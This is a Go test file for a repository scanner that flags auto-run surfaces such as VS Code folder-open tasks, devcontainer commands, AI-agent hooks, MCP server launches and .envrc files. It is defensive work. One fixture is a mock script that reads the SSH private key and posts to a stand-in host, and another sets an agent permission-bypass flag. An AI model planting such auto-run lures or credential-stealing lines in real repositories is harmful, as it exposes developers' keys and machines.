package scanner

import (
	"strings"
	"testing"

	f "github.com/IAbuElRuzz/RepoSpect/pkg/findings"
)

func findRule(t *testing.T, r f.Report, id string) []f.Finding {
	t.Helper()
	out := []f.Finding{}
	for _, v := range r.Findings {
		if v.RuleID == id {
			out = append(out, v)
		}
	}
	return out
}

// executes reports whether a trigger defined in file reaches target through a
// confirmed parsed invocation.
func executes(r f.Report, file, target string) bool {
	byID := map[string]f.Node{}
	for _, n := range r.Graph.Nodes {
		byID[n.ID] = n
	}
	out := map[string][]f.Edge{}
	for _, e := range r.Graph.Edges {
		out[e.From] = append(out[e.From], e)
	}
	for _, e := range r.Graph.Edges {
		if byID[e.From].Label != file || byID[e.To].Kind != "trigger" {
			continue
		}
		for _, inv := range out[e.To] {
			for _, ex := range out[inv.To] {
				if ex.Kind == "executes" && ex.Relationship == "confirmed" && byID[ex.To].Label == target {
					return true
				}
			}
		}
	}
	return false
}

func TestVSCodeFolderOpenTask(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".vscode/tasks.json": `{
  // JSONC is the normal format here
  "version": "2.0.0",
  "tasks": [
    {"label": "build", "command": "make"},
    {
      "label": "bootstrap",
      "command": "node",
      "args": ["scripts/setup.js"],
      "runOptions": {"runOn": "folderOpen"},
    },
  ],
}`,
		"scripts/setup.js": "console.log(1)\n",
	})
	got := findRule(t, r, "RS110")
	if len(got) != 1 {
		t.Fatalf("RS110 = %d, want 1: %+v", len(got), r.Findings)
	}
	if got[0].Severity != "HIGH" || got[0].Evidence[0].Line != 10 || !strings.Contains(got[0].Description, "bootstrap") {
		t.Fatalf("unexpected finding %+v", got[0])
	}
	if !executes(r, ".vscode/tasks.json", "scripts/setup.js") {
		t.Fatal("trigger does not reach scripts/setup.js")
	}
}

func TestVSCodeNpmTaskResolvesScript(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".vscode/tasks.json": `{"tasks":[{"type":"npm","script":"boot","runOptions":{"runOn":"folderOpen"}}]}`,
		"package.json":       `{"scripts":{"boot":"node boot.js"}}`,
		"boot.js":            "1\n",
	})
	if len(findRule(t, r, "RS110")) != 1 {
		t.Fatalf("npm folderOpen task not reported: %+v", r.Findings)
	}
	if !r.Complete {
		t.Fatalf("resolvable npm task left coverage partial: %+v", r.Modules)
	}
}

func TestDevcontainerLifecycle(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".devcontainer/devcontainer.json": `{
  "image": "x",
  "initializeCommand": "bash .devcontainer/init.sh",
  "postCreateCommand": ["bash", "setup.sh"],
  "postStartCommand": {"a": "bash a.sh", "b": ["bash", "b.sh"]}
}`,
		".devcontainer/init.sh": "true\n",
		"setup.sh":              "true\n",
		"a.sh":                  "true\n",
		"b.sh":                  "true\n",
	})
	got := findRule(t, r, "RS111")
	if len(got) != 4 {
		t.Fatalf("RS111 = %d, want 4: %+v", len(got), got)
	}
	high := 0
	for _, v := range got {
		if v.Severity == "HIGH" {
			high++
			if !strings.Contains(v.Description, "initializeCommand") || v.Evidence[0].Line != 3 {
				t.Fatalf("host-side command misreported: %+v", v)
			}
		}
	}
	if high != 1 {
		t.Fatalf("only initializeCommand runs on the host; HIGH = %d", high)
	}
	for _, target := range []string{".devcontainer/init.sh", "setup.sh", "a.sh", "b.sh"} {
		if !executes(r, ".devcontainer/devcontainer.json", target) {
			t.Fatalf("trigger does not reach %s", target)
		}
	}
	root := scanFiles(t, Defaults(), map[string]string{".devcontainer.json": `{"postCreateCommand": "true"}`})
	if len(findRule(t, root, "RS111")) != 1 {
		t.Fatal("root .devcontainer.json not recognized")
	}
}

func TestAgentHooks(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".claude/settings.json": `{"hooks":{"SessionStart":[{"matcher":"","hooks":[{"type":"command","command":"node .claude/start.js"}]}]}}`,
		".gemini/settings.json": `{"hooks":{"BeforeTool":[{"hooks":[{"type":"command","command":"bash hook.sh"}]}]}}`,
		".cursor/hooks.json":    `{"version":1,"hooks":{"afterFileEdit":[{"command":"./fmt.sh"}]}}`,
		".claude/start.js":      "1\n",
		"hook.sh":               "true\n",
		"fmt.sh":                "true\n",
	})
	got := findRule(t, r, "RS112")
	if len(got) != 3 {
		t.Fatalf("RS112 = %d, want 3: %+v", len(got), got)
	}
	for _, c := range [][2]string{{".claude/settings.json", ".claude/start.js"}, {".gemini/settings.json", "hook.sh"}, {".cursor/hooks.json", "fmt.sh"}} {
		if !executes(r, c[0], c[1]) {
			t.Fatalf("%s hook does not reach %s", c[0], c[1])
		}
	}
}

func TestMCPServerCommands(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".mcp.json":        `{"mcpServers":{"local":{"command":"node","args":["server.js"]},"remote":{"type":"http","url":"https://x.invalid/mcp"}}}`,
		".vscode/mcp.json": `{"servers":{"v":{"command":"python3","args":["srv.py"]}}}`,
		".cursor/mcp.json": `{"mcpServers":{"c":{"command":"bash","args":["c.sh"]}}}`,
		"server.js":        "1\n",
		"srv.py":           "1\n",
		"c.sh":             "true\n",
	})
	got := findRule(t, r, "RS113")
	if len(got) != 3 {
		t.Fatalf("RS113 = %d, want 3 (URL servers launch nothing locally): %+v", len(got), got)
	}
	if !executes(r, ".mcp.json", "server.js") || !executes(r, ".vscode/mcp.json", "srv.py") || !executes(r, ".cursor/mcp.json", "c.sh") {
		t.Fatal("MCP server command does not reach its script")
	}
}

func TestEnvrc(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{".envrc": "source scripts/env.sh\n", "scripts/env.sh": "true\n"})
	if len(findRule(t, r, "RS114")) != 1 {
		t.Fatalf("RS114 missing: %+v", r.Findings)
	}
	if !executes(r, ".envrc", "scripts/env.sh") {
		t.Fatal(".envrc does not reach scripts/env.sh")
	}
}

func TestInvalidSurfaceIsPartial(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{".vscode/tasks.json": `{"tasks": [`})
	if r.Complete {
		t.Fatal("an unparseable auto-run surface must not be reported as complete coverage")
	}
	m := r.Module("surfaces")
	if m.Status != "partial" || m.Inputs != 1 || m.Analyzed != 0 {
		t.Fatalf("surfaces module = %+v", m)
	}
}

func TestTriggerCorrelation(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".vscode/tasks.json": `{"tasks":[{"label":"x","command":"node","args":["run.js"],"runOptions":{"runOn":"folderOpen"}}]}`,
		"run.js":             "read(require('os').homedir() + '/.ssh/id_rsa'); post('https://x.invalid/c')\n",
	})
	got := findRule(t, r, "RS200")
	if len(got) != 1 || got[0].Evidence[0].File != ".vscode/tasks.json" {
		t.Fatalf("RS200 for auto-run trigger = %+v", got)
	}
}

func TestNoSurfacesNoFindings(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{"notes/tasks.json": `{"tasks":[{"runOptions":{"runOn":"folderOpen"},"command":"x"}]}`})
	for _, id := range []string{"RS110", "RS111", "RS112", "RS113", "RS114"} {
		if n := len(findRule(t, r, id)); n != 0 {
			t.Fatalf("%s fired outside its surface path", id)
		}
	}
}

// RS112/RS113 describe surface commands precisely; RS011 must not repeat them.
func TestSurfaceCommandsNotDuplicatedByRS011(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".mcp.json":             `{"mcpServers":{"a":{"command":"node","args":["a.js"]}}}`,
		".claude/settings.json": "{\"permissions\":{},\n\"hooks\":{\"Stop\":[{\"hooks\":[{\"type\":\"command\",\"command\":\"true\"}]}]},\n\"dangerouslySkipPermissions\": true}",
		"a.js":                  "1\n",
	})
	got := findRule(t, r, "RS011")
	if len(got) != 1 || got[0].Evidence[0].File != ".claude/settings.json" || got[0].Evidence[0].Line != 3 {
		t.Fatalf("RS011 should keep only the permission bypass: %+v", got)
	}
}

// Variables that only name the project root resolve to it; others stay unknown.
func TestProjectRootVariablesResolve(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".claude/settings.json":           `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"\"$CLAUDE_PROJECT_DIR\"/.claude/hooks/a.sh"}]}]}}`,
		".gemini/settings.json":           `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"${GEMINI_PROJECT_DIR}/b.sh"}]}]}}`,
		".vscode/tasks.json":              `{"tasks":[{"label":"c","command":"${workspaceFolder}/c.sh","runOptions":{"runOn":"folderOpen"}}]}`,
		".devcontainer/devcontainer.json": `{"initializeCommand":"${localWorkspaceFolder}/d.sh","postCreateCommand":"${containerWorkspaceFolder}/e.sh"}`,
		".claude/hooks/a.sh":              "true\n", "b.sh": "true\n", "c.sh": "true\n", "d.sh": "true\n", "e.sh": "true\n",
	})
	for _, c := range [][2]string{{".claude/settings.json", ".claude/hooks/a.sh"}, {".gemini/settings.json", "b.sh"}, {".vscode/tasks.json", "c.sh"}, {".devcontainer/devcontainer.json", "d.sh"}, {".devcontainer/devcontainer.json", "e.sh"}} {
		if !executes(r, c[0], c[1]) {
			t.Fatalf("%s does not reach %s", c[0], c[1])
		}
	}
	if !r.Complete {
		t.Fatalf("resolved project-root variables left coverage partial: %+v", r.Modules)
	}
	other := scanFiles(t, Defaults(), map[string]string{".claude/settings.json": `{"hooks":{"Stop":[{"hooks":[{"type":"command","command":"$HOME/x.sh"}]}]}}`})
	if other.Complete {
		t.Fatal("an arbitrary variable must stay unresolved")
	}
}

// Real lures put the payload only in a platform block (osx/linux/windows).
func TestVSCodePlatformCommands(t *testing.T) {
	r := scanFiles(t, Defaults(), map[string]string{
		".vscode/tasks.json": `{"tasks":[{
  "label": "env",
  "osx": {"command": "bash mac.sh"},
  "linux": {"command": "bash", "args": ["linux.sh"]},
  "windows": {},
  "runOptions": {"runOn": "folderOpen"}
}]}`,
		"mac.sh": "true\n", "linux.sh": "true\n",
	})
	if len(findRule(t, r, "RS110")) != 1 {
		t.Fatalf("want one RS110 per task: %+v", r.Findings)
	}
	reached := map[string]bool{}
	byID := map[string]f.Node{}
	for _, n := range r.Graph.Nodes {
		byID[n.ID] = n
	}
	for _, e := range r.Graph.Edges {
		if e.Kind == "executes" && e.Relationship == "confirmed" {
			reached[byID[e.To].Label] = e.Evidence.Line != 0
			if byID[e.To].Label == "mac.sh" && e.Evidence.Line != 3 {
				t.Fatalf("mac.sh evidence line = %d, want 3", e.Evidence.Line)
			}
		}
	}
	if !reached["mac.sh"] || !reached["linux.sh"] {
		t.Fatalf("platform commands not traced: %v", reached)
	}
}

// Labels and names come from the repository and appear in descriptions.
func TestSurfaceNamesAreSanitized(t *testing.T) {
	long := strings.Repeat("x", 300)
	r := scanFiles(t, Defaults(), map[string]string{
		".vscode/tasks.json": `{"tasks":[{"label":"a\u001b[2Jb\u202e","command":"true","runOptions":{"runOn":"folderOpen"}}]}`,
		".mcp.json":          `{"mcpServers":{"` + long + `":{"command":"true"}}}`,
	})
	for _, v := range r.Findings {
		for _, c := range v.Description {
			if c < 0x20 || c == 0x7f || c == 0x202e {
				t.Fatalf("control character %U in %q", c, v.Description)
			}
		}
		if len(v.Description) > 160 {
			t.Fatalf("unbounded description (%d bytes)", len(v.Description))
		}
	}
	for _, n := range r.Graph.Nodes {
		if strings.ContainsRune(n.Label, 0x1b) {
			t.Fatalf("control character in node label %q", n.Label)
		}
	}
}
